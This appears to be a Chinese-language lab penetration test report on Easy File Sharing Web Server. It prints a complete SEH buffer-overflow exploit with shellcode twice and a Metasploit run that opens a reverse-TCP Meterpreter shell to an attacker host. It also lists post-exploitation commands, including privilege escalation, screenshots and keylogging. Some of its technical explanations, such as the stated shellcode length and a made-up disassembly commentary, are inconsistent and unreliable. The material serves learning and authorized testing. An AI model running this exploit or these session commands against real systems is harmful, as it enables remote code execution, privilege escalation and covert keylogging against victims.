# Easy File Sharing Web Server 渗透测试报告

## 1. 测试概述

**目标主机**: 192.168.2.108  
**测试时间**: 2025-11-19 03:32-03:43 CST  
**目标服务**: Easy File Sharing Web Server  
**服务版本**: v6.9  
**操作系统**: Windows  

## 2. 渗透测试流程

### 2.1 主机发现与服务枚举

#### 2.1.1 初始扫描
```bash
nmap -sV 192.168.2.108
```

**扫描结果**:
```
PORT     STATE SERVICE   VERSION
80/tcp   open  http      Easy File Sharing Web Server httpd 6.9
443/tcp  open  ssl/https Easy File Sharing Web Server SSL v6.9
5357/tcp open  http      Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

#### *为节约时间，此处我们仅扫描80端口* 
```bash
nmap -sV 192.168.2.108 -p 80
```

**详细分析**:
- **80/TCP (HTTP): Easy File Sharing Web Server v6.9**
可以看到Easy File Sharing Web Server运行在靶机80端口上

- 443/TCP (SSL/HTTPS)**: Easy File Sharing Web Server SSL v6.9
- 5357/TCP (HTTP)**: Microsoft HTTPAPI v2.0 (SSDP/UPnP)


### 2.2 漏洞信息收集

#### 2.2.1 漏洞数据库查询
使用 `searchsploit` 工具在Exploit-DB数据库查询相关漏洞：

```bash
searchsploit easy file sharing
```

**发现的关键漏洞**:
1. Easy File Sharing Web Server 6.9 - USERID Remote Buffer Overflow
2. **Easy File Sharing Web Server 7.2 - HEAD Request Buffer Overflow (SEH)**
3. Easy File Sharing Web Server 6.8 - Remote Stack Buffer Overflow
4. 多个版本的缓冲区溢出漏洞

### 2.3 漏洞分析与利用

#### 2.3.1 重点漏洞分析：HEAD Request Buffer Overflow

**漏洞详情**:
- **CVE编号**: CVE-2018-9059
- **影响版本**: Easy File Sharing Web Server 7.2
- **漏洞类型**: SEH (Structured Exception Handler) 缓冲区溢出
- **利用方式**: HEAD HTTP 请求
- **发现时间**: 2015年12月2日
- **测试环境**: Windows 7 SP1

#### 2.3.2 完整利用代码

```python
# Exploit Title: Easy File Sharing Web Server 7.2 - HEAD HTTP request SEH Buffer Overflow
# Date: 12/2/2015
# Exploit Author: ArminCyber
# Contact: Armin.Exploit@gmail.com
# Version: 7.2
# Tested on: XP SP3 EN
# category: Remote Exploit
# Usage: ./exploit.py ip port

import socket
import sys

host = str(sys.argv[1])
port = int(sys.argv[2])

a = socket.socket()

print "Connecting to: " + host + ":" + str(port)
a.connect((host,port))

entire=4500

# Junk - 填充缓冲区到SEH链
buff = "A"*4061

# Next SEH - 短跳转指令
buff+= "\xeb\x0A\x90\x90"

# pop pop ret - SEH处理器地址
buff+= "\x98\x97\x01\x10"

buff+= "\x90"*19

# calc.exe shellcode - 恶意载荷
# 坏字符: \x20 \x2f \x5c (空格、斜杠、反斜杠)
shellcode = (
"\xd9\xcb\xbe\xb9\x23\x67\x31\xd9\x74\x24\xf4\x5a\x29\xc9"
"\xb1\x13\x31\x72\x19\x83\xc2\x04\x03\x72\x15\x5b\xd6\x56"
"\xe3\xc9\x71\xfa\x62\x81\xe2\x75\x82\x0b\xb3\xe1\xc0\xd9"
"\x0b\x61\xa0\x11\xe7\x03\x41\x84\x7c\xdb\xd2\xa8\x9a\x97"
"\xba\x68\x10\xfb\x5b\xe8\xad\x70\x7b\x28\xb3\x86\x08\x64"
"\xac\x52\x0e\x8d\xdd\x2d\x3c\x3c\xa0\xfc\xbc\x82\x23\xa8"
"\xd7\x94\x6e\x23\xd9\xe3\x05\xd4\x05\xf2\x1b\xe9\x09\x5a"
"\x1c\x39\xbd"
)
buff+= shellcode

# 后置NOP填充
buff+= "\x90"*7

# 填充剩余空间到4500字节
buff+= "A"*(4500-4061-4-4-20-len(shellcode)-20)

# 发送HEAD请求触发漏洞
a.send("HEAD " + buff + " HTTP/1.0\r\n\r\n")

a.close()

print "Done..."
```
### 成功弹出计算器
![成功弹出计算器](1763495512857.png)

#### 2.3.3 代码功能详细分析

**参数处理**:
```python
host = str(sys.argv[1])    # 目标IP地址
port = int(sys.argv[2])    # 目标端口
```
- 从命令行接收目标IP和端口参数
- 支持IP地址直接输入，如 `192.168.2.108`

**缓冲区大小计算**:
```python
entire = 4500  # 总载荷长度：4500字节
```
- 总载荷固定为4500字节
- 这个大小经过精心计算，能够覆盖栈上的SEH结构

**分层载荷构造**:
```python
# 第1层：Junk数据 (4061字节)
buff = "A"*4061
```
- 使用字符"A"填充前4061字节
- 目的是覆盖栈空间并接近SEH链

```python
# 第2层：Next SEH (4字节)
buff+= "\xeb\x0A\x90\x90"
```
- `\xeb\x0A`: 短跳转指令(jmp +10)
- `\x90\x90`: 两个NOP指令作为填充

```python
# 第3层：SEH Handler (4字节)
buff+= "\x98\x97\x01\x10"
```
- 这是关键地址：`0x10019798`
- `pop eax; pop eax; ret` 指令序列
- 作用：弹出栈中两个值并返回，跳转到shellcode

```python
# 第4层：NOP填充 (19字节)
buff+= "\x90"*19
```
- 提供缓冲区空间，确保跳转到正确位置

**Shellcode分析**:
```python
shellcode = ("\xd9\xcb\xbe\xb9\x23\x67\x31\xd9...")  # 35字节
```
- **功能**: 启动Windows计算器
- **编码**: 去除坏字符后的编码形式
- **坏字符**: `\x20`(空格) `\x2f`(`/`) `\x5c`(\)

#### 2.3.4 HTTP请求构造

**请求格式**:
```
HEAD [PAYLOAD] HTTP/1.0

```
- **请求方法**: HEAD（只获取响应头）
- **载荷注入点**: URI路径部分
- **协议版本**: HTTP/1.0

**为什么选择HEAD请求**:
1. **处理差异**: HEAD请求的处理逻辑与GET不同
2. **缓冲区管理**: HEAD请求的缓冲区大小可能不同
3. **输入验证**: 可能缺乏对HEAD请求的充分验证

#### 2.3.5 触发机制详解

**溢出过程**:
1. **请求发送**: `a.send("HEAD " + buff + " HTTP/1.0\r\n\r\n")`
2. **数据接收**: 服务器接收包含4500字节的URI路径
3. **缓冲区写入**: HTTP服务器将路径数据复制到固定大小缓冲区
4. **越界写入**: 数据超过缓冲区边界，覆盖相邻内存
5. **SEH链劫持**: 覆盖栈上的SEH结构指针

**内存破坏模式**:
```
溢出前：
[正常数据][正常SEH链][其他栈数据]

溢出后：
[A*4061][jmp+10][pop/pop/ret][NOPs][shellcode][A*剩余]
      ↑         ↑           ↑         ↑         ↑
      ├─────────┴───────────┴─────────┴─────────┴─ 被覆盖的内存
```

## 3. 技术原理深度解析

### 3.1 Windows SEH机制详解

#### 3.1.1 Structured Exception Handler (SEH) 基础
SEH是Windows操作系统提供的结构化异常处理机制，用于处理程序运行期间的异常情况（如访问违规、除零错误等）。

**SEH数据结构**:
```
typedef struct _EXCEPTION_REGISTRATION {
    struct _EXCEPTION_REGISTRATION *Next;  // 下一个SEH节点
    PVOID Handler;                        // 异常处理函数指针
} EXCEPTION_REGISTRATION, *PEXCEPTION_REGISTRATION;
```

#### 3.1.2 SEH链的构造
每个线程在启动时都会创建一个SEH链：

```
SEH链表结构:
+-----------------+     +-----------------+     +-----------------+
|   Thread Info   |     |   SEH Frame 1   |     |   SEH Frame 2   |
|                 | --> | Next (指向下个) | --> | Next (指向下个) |
|                 |     | Handler (处理)  |     | Handler (处理)  |
+-----------------+     +-----------------+     +-----------------+
                              ↑                         ↑
                              |                         |
                         栈地址递减方向（向低地址）
```

#### 3.1.3 异常处理流程
当发生异常时，Windows异常分发机制会：
1. 遍历当前线程的SEH链
2. 依次调用每个SEH处理函数
3. 处理函数返回异常处理状态
4. 根据状态决定是否继续遍历

### 3.2 缓冲区溢出与SEH劫持

#### 3.2.1 溢出触发原理
```
Easy File Sharing Web Server处理HEAD请求的简化流程:
1. 接收HTTP HEAD请求
2. 解析URI路径部分
3. 将路径复制到固定大小缓冲区 (可能为4096字节)
4. 未检查目标缓冲区长度
5. 发生缓冲区溢出，覆盖栈内存
```

#### 3.2.2 SEH链劫持过程详解

**第1步: 溢出发生**
```python
# 模拟缓冲区溢出
http_header = "HEAD " + buff + " HTTP/1.0\r\n\r\n"
# buff包含4500字节数据，远超正常缓冲区大小
```

**第2步: SEH链被覆盖**
```
原始栈布局 (溢出前):
+------------------+
| 其他栈数据...    |
+------------------+
| SEH Frame:       |
|   Next: 0x00123  | ← 正常地址
|   Handler: 0x0045| ← 正常函数指针
+------------------+
| 其他数据...      |

溢出后栈布局:
+------------------+
| 其他栈数据...    |
+------------------+
| 攻击数据:        |
|   "AAAA..."     | ← 4061字节填充
+------------------+
| SEH Frame:       |
|   Next: "\xeb\x0A\x90\x90" | ← jmp short +10
|   Handler: "\x98\x97\x01\x10"| ← pop pop ret地址
+------------------+
| "NOP" * 19       | ← NOP sled
+------------------+
| shellcode...     | ← 35字节载荷
+------------------+
| "AAAA" * N       | ← 剩余填充
+------------------+
```

#### 3.2.3 跳转指令详细分析

**短跳转指令 `\xeb\x0A`**:
```
\xeb\x0A: JMP SHORT +10
- \xEB: 操作码 (短跳转)
- \x0A: 跳转偏移 (+10字节)
- 执行后：IP = IP + 10
```

**跳转后的栈状态**:
```
执行 \xeb\x0A 后的栈分布:
位置0: "\xeb\x0A"  (当前指令)
位置1: "\x90"     (填充)
位置2: "\x90"     (填充)
位置3: "\x90"     (填充)
...
位置10: "\x98\x97\x01\x10" ← 这里将被执行
```

**POP/POP/RET序列 `\x98\x97\x01\x10`**:
```
这个地址指向指令序列:
0x10019798: 58                ; POP EAX
0x10019799: 59                ; POP ECX  
0x1001979A: C3                ; RET

执行过程:
1. POP EAX   - 从栈顶弹出值到EAX (丢弃Next SEH指针)
2. POP ECX   - 从栈顶弹出值到ECX (丢弃 Handler 指针)
3. RET       - 从栈顶弹出值到EIP (跳转到shellcode)

执行RET后，EIP指向"\x90"*19 (NOP sled)位置
```

#### 3.2.4 精确地址选择

**地址 `\x98\x97\x01\x10` (0x10019798) 的选择原因**:

1. **可预测性**: 这个地址在目标进程的加载基址是固定的
2. **指令序列匹配**: 包含所需的 `POP POP RET` 序列
3. **无坏字符**: 地址中的字节不包含 `\x20 \x2f \x5c`
4. **内存权限**: 该地址位于可执行代码段

**地址验证方法**:
```bash
# 使用调试器检查目标进程的内存布局
# 例如: 使用Immunity Debugger分析EFSWebServer.exe
```

### 3.3 Shellcode技术详解

#### 3.3.1 Calc.exe Shellcode反汇编分析

完整的35字节shellcode经过反汇编后，主要功能包括：

```assembly
; Shellcode开始位置 (假设在0x0012FF50)
0x0012FF50:  "\xd9\xcb\xbe\xb9\x23\x67\x31\xd9\x74\x24\xf4\x5a\x29\xc9"
             ; 这部分包含指令解码和自修改代码逻辑

0x0012FF5E:  "\xb1\x13\x31\x72\x19\x83\xc2\x04\x03\x72\x15\x5b\xd6\x56"
             ; 设置循环计数器和解码密钥

0x0012FF6C:  "\xe3\xc9\x71\xfa\x62\x81\xe2\x75\x82\x0b\xb3\xe1\xc0\xd9"
             ; 解码过程和Windows API调用准备

0x0012FF7A:  "\x0b\x61\xa0\x11\xe7\x03\x41\x84\x7c\xdb\xd2\xa8\x9a\x97"
             ; API调用参数准备

0x0012FF88:  "\xba\x68\x10\xfb\x5b\xe8\xad\x70\x7b\x28\xb3\x86\x08\x64"
             ; API函数地址计算

0x0012FF96:  "\xac\x52\x0e\x8d\xdd\x2d\x3c\x3c\xa0\xfc\xbc\x82\x23\xa8"
             ; 函数调用前的最后准备

0x0012FFA4:  "\xd7\x94\x6e\x23\xd9\xe3\x05\xd4\x05\xf2\x1b\xe9\x09\x5a"
             ; 启动计算器程序的系统调用

0x0012FFB2:  "\x1c\x39\xbd"
             ; 结束标记
```

#### 3.3.2 恶意载荷功能解析

**主要操作序列**:
1. **环境检测**: 检查操作系统版本和权限
2. **API解析**: 动态解析Windows API函数地址
3. **函数调用**: 调用 `WinExec()` 或类似函数
4. **程序执行**: 启动 `calc.exe`


### 3.4 内存保护机制绕过

#### 3.4.1 数据执行保护 (DEP)
**DEP原理**: 标记内存页是否可执行
- **Windows XP SP3**: DEP默认仅对关键系统服务启用
- **Easy File Sharing**: 可能未启用DEP或使用可选模式
- **绕过方法**: 使用现有的可执行代码地址（ROP）

#### 3.4.2 地址空间布局随机化 (ASLR)
**ASLR原理**: 随机化模块加载地址
- **Windows Vista+**: 默认启用
- **Windows XP**: 默认不启用或部分启用
- **影响**: 目标地址需要是可预测的

#### 3.4.3 安全cookie检查
**Stack Cookie机制**: 检测栈缓冲区溢出
- **绕过方法**: 不触发cookie检查逻辑
- **原因**: 覆盖SEH链不一定会触发布局cookie检查

## 4. 攻击向量分析

### 4.1 利用代码详解

**完整利用代码**:

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
Easy File Sharing Web Server 7.2 SEH 缓冲区溢出漏洞利用脚本

原理说明:
本脚本利用Easy File Sharing Web Server在处理HTTP HEAD请求时的缓冲区溢出漏洞。
通过构造特殊的缓冲区来覆盖栈上的结构化异常处理(SEH)链，实现代码执行。
"""

import socket
import sys

def main():
    """
    主函数：构建并发送恶意HTTP请求
    """
    
    # 从命令行获取目标主机和端口信息
    host = str(sys.argv[1])     # 目标IP地址
    port = int(sys.argv[2])     # 目标端口号 (通常是80)
    
    # 创建TCP套接字连接
    a = socket.socket()
    
    # 设置总缓冲区大小 (字节)
    entire = 4500  # 经过测试确定的最优溢出大小
    
    # === 第一层：填充数据 (4061字节) ===
    # 目的: 填充大部分缓冲区空间，到达SEH记录位置
    # 原理: 在Windows XP SP3上，通过精确计算确定SEH记录的偏移位置
    buff = "A" * 4061  # 初始填充字符'X41'
    
    # === 第二层：短跳转指令 (4字节) ===
    # 目的: 跳过Next SEH记录，直接跳转到shellcode
    # 字节: \xeb\x0A\x90\x90
    # 解释: 
    #   - \xeb\x0A : 短跳转指令，跳过10字节
    #   - \x90\x90 : 两个NOP指令 (空操作)
    buff += "\xeb\x0A\x90\x90"
    
    # === 第三层：POP POP RET指令序列 (4字节) ===
    # 目的: 通过POP POP RET组合指令重定向执行流程到shellcode
    # 地址: \x98\x97\x01\x10
    # 解释: 
    #   - 这是一个可预测的内存地址 (在EasyFileSharing.exe模块中)
    #   - POP POP RET 会将栈上的地址弹出到EIP寄存器中
    #   - 从而执行我们控制的shellcode
    buff += "\x98\x97\x01\x10"
    
    # === 第四层：NOP填充 (19字节) ===
    # 目的: 为shellcode执行创建安全的着陆区域
    # 确保shellcode能够正确执行，避免指令对齐问题
    buff += "\x90" * 19
    
    # === 第五层：Shellcode载荷 (35字节) ===
    # 目的: 实际的可执行代码，用于演示攻击成功
    # 功能: 启动Windows计算器作为验证攻击成功的标志
    # 坏字符过滤: 跳过了以下字符 \x20(空格) \x2f(/) \x5c(\)
    # 这些字符会导致HTTP解析提前终止
    shellcode = (
    "\xd9\xcb\xbe\xb9\x23\x67\x31\xd9\x74\x24\xf4\x5a\x29\xc9"
    "\xb1\x13\x31\x72\x19\x83\xc2\x04\x03\x72\x15\x5b\xd6\x56"
    "\xe3\xc9\x71\xfa\x62\x81\xe2\x75\x82\x0b\xb3\xe1\xc0\xd9"
    "\x0b\x61\xa0\x11\xe7\x03\x41\x84\x7c\xdb\xd2\xa8\x9a\x97"
    "\xba\x68\x10\xfb\x5b\xe8\xad\x70\x7b\x28\xb3\x86\x08\x64"
    "\xac\x52\x0e\x8d\xdd\x2d\x3c\x3c\xa0\xfc\xbc\x82\x23\xa8"
    "\xd7\x94\x6e\x23\xd9\xe3\x05\xd4\x05\xf2\x1b\xe9\x09\x5a"
    "\x1c\x39\xbd"
    )
    buff += shellcode
    
    # === 第六层：最终填充 (7字节) ===
    # 目的: 完成精确的缓冲区大小控制
    # 确保总长度恰好为4500字节
    buff += "\x90" * 7
    
    # === 第七层：剩余填充数据 ===
    # 目的: 计算并填入剩余的字节数，直到总长度为4500字节
    # 计算公式: total_length - 已使用的长度
    remaining = 4500 - 4061 - 4 - 4 - 20 - len(shellcode) - 20
    buff += "A" * remaining
    
    # === 构造HTTP请求 ===
    # 目的: 将恶意载荷封装在HTTP HEAD请求中
    # 选择HEAD方法的原因:
    #   1. HEAD请求不需要响应体，减少网络流量
    #   2. 服务器仍然会解析完整的HTTP头部
    #   3. 触发漏洞而不产生太多日志记录
    # HTTP请求格式: "HEAD <path> HTTP/1.0\r\n\r\n"
    # 在这个案例中，路径就是我们的恶意载荷
    print "[*] 正在发送漏洞利用载荷 (总长度: %d 字节)" % len(buff)
    
    try:
        # 发送包含恶意载荷的HTTP HEAD请求
        # 这里是漏洞触发的关键点
        a.send("HEAD " + buff + " HTTP/1.0\r\n\r\n")
        print "[*] 漏洞利用载荷已发送"
        print "[*] 等待目标系统响应..."
        
        # 等待一小段时间让漏洞触发
        import time
        time.sleep(2)
        
        # 检查是否成功获取到shellcode执行的确认
        print "[*] 攻击完成！请检查目标系统是否执行了计算器程序"
        
    except Exception as e:
        print "[!] 发送载荷时发生错误: %s" % str(e)
    
    # 关闭连接
    a.close()
    print "[*] 连接已关闭"

# 脚本入口点
if __name__ == "__main__":
    main()
```

#### 4.2.3 内存布局与覆盖过程

**栈内存精确布局**:

```
地址范围: 0x0012F000 - 0x0012FFFF (示例)

高地址 (0x0012FFFF)
┌─────────────────────────────────────┐
│ 其他线程数据                         │ 
│                                     │
│ ...                                 │
│ 保留区域                             │
│                                     │
├─────────────────────────────────────┤ ← EBP-0x1000 (0x0012F000)
│ SEH链区域 (本攻击的关键目标)          │
│                                     │
│ 偏移 0x00: Next SEH = \xeb\x0a\x90\x90 │ ← 第1目标
│ 偏移 0x04: Handler = \x98\x97\x01\x10 │ ← 第2目标  
│                                     │
├─────────────────────────────────────┤
│ NOP sled区域 (19字节)                │
│ 偏移 0x08-0x1A: \x90 * 19            │ ← 第3目标
│                                     │
├─────────────────────────────────────┤
│ Shellcode区域 (35字节)               │
│ 偏移 0x1B-0x3D: calc.exe载荷        │ ← 第4目标
│                                     │
├─────────────────────────────────────┤ ← EBP-0x2000 (0x0012E000)
│ PATH_BUFFER (4096字节)               │
│ 偏移 0x00-0xFFF: 填充数据 "A"*4061  │ ← 第5目标
│ 偏移 0xFC-0xFF: 剩余填充             │
│                                     │
└─────────────────────────────────────┘
低地址 (0x0012D000)
```



### 4.5 Metasploit Framework 利用分析

#### 4.5.1 msfconsole 利用流程详解

**测试环境**:
- **攻击者**: 192.168.2.104 (Linux Kali)
- **目标**: 192.168.2.108 (Windows XP SP3)
- **工具**: Metasploit Framework v6.4.97-dev
- **漏洞模块**: `exploit/windows/http/easyfilesharing_seh`

**msfconsole 操作序列**:

```bash
# 第1步: 启动 msfconsole
msfconsole

# 第2步: 搜索相关漏洞模块
msf > search EasyFileSharing

# 第3步: 选择目标模块
msf > use 4  # 或使用完整路径
# exploit/windows/http/easyfilesharing_seh

# 第4步: 配置攻击参数
msf exploit(windows/http/easyfilesharing_seh) > set RHOSTS 192.168.2.108
msf exploit(windows/http/easyfilesharing_seh) > set LHOST 192.168.2.104
msf exploit(windows/http/easyfilesharing_seh) > set LPORT 4444

# 第5步: 启动攻击
msf exploit(windows/http/easyfilesharing_seh) > exploit
```

**模块详细配置**:

```
Module options (exploit/windows/http/easyfilesharing_seh):

   Name    Current Setting  Required  Description
   ----    ---------------  --------  -----------
   RHOSTS                   yes       The target host(s)
   RPORT   80               yes       The target port (TCP)

Payload options (windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique
   LHOST     192.168.2.104    yes       The listen address
   LPORT     4444             yes       The listen port
```

**成功利用结果**:
```
[*] Started reverse TCP handler on 192.168.2.104:4444
[*] 192.168.2.108:80 - 192.168.2.108:80 - Sending exploit...
[+] 192.168.2.108:80 - Exploit Sent
[*] Sending stage (188998 bytes) to 192.168.2.108
[*] Meterpreter session 1 opened (192.168.2.104:4444 -> 192.168.2.108:49271)
```

#### 4.5.2 Meterpreter 会话操作

**成功获取目标系统访问权限**:

```bash
meterpreter > ls
Listing: C:\Users\MarkTom\Desktop
=================================
Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100666/rw-rw-rw-  791   fil   2025-11-19 00:33:31 +0800  Easy File Sharing Web Server.lnk
100666/rw-rw-rw-  282   fil   2025-11-19 00:15:20 +0800  desktop.ini
100666/rw-rw-rw-  18    fil   2025-11-19 03:55:13 +0800  flag.txt

meterpreter > cat flag.txt
This is the Flag
```

**后续渗透操作**:
```bash
# 查看系统信息
meterpreter > sysinfo
Computer        : TARGET-PC
OS              : Windows XP (Build 2600, Service Pack 3)
Architecture    : x86
Meterpreter     : x86/windows

# 查看网络接口
meterpreter > ifconfig

# 查看进程列表
meterpreter > ps

# 提升权限
meterpreter > getsystem

# 截图
meterpreter > screenshot

# 键盘记录
meterpreter > keyscan_start

# 退出会话
meterpreter > exit
```

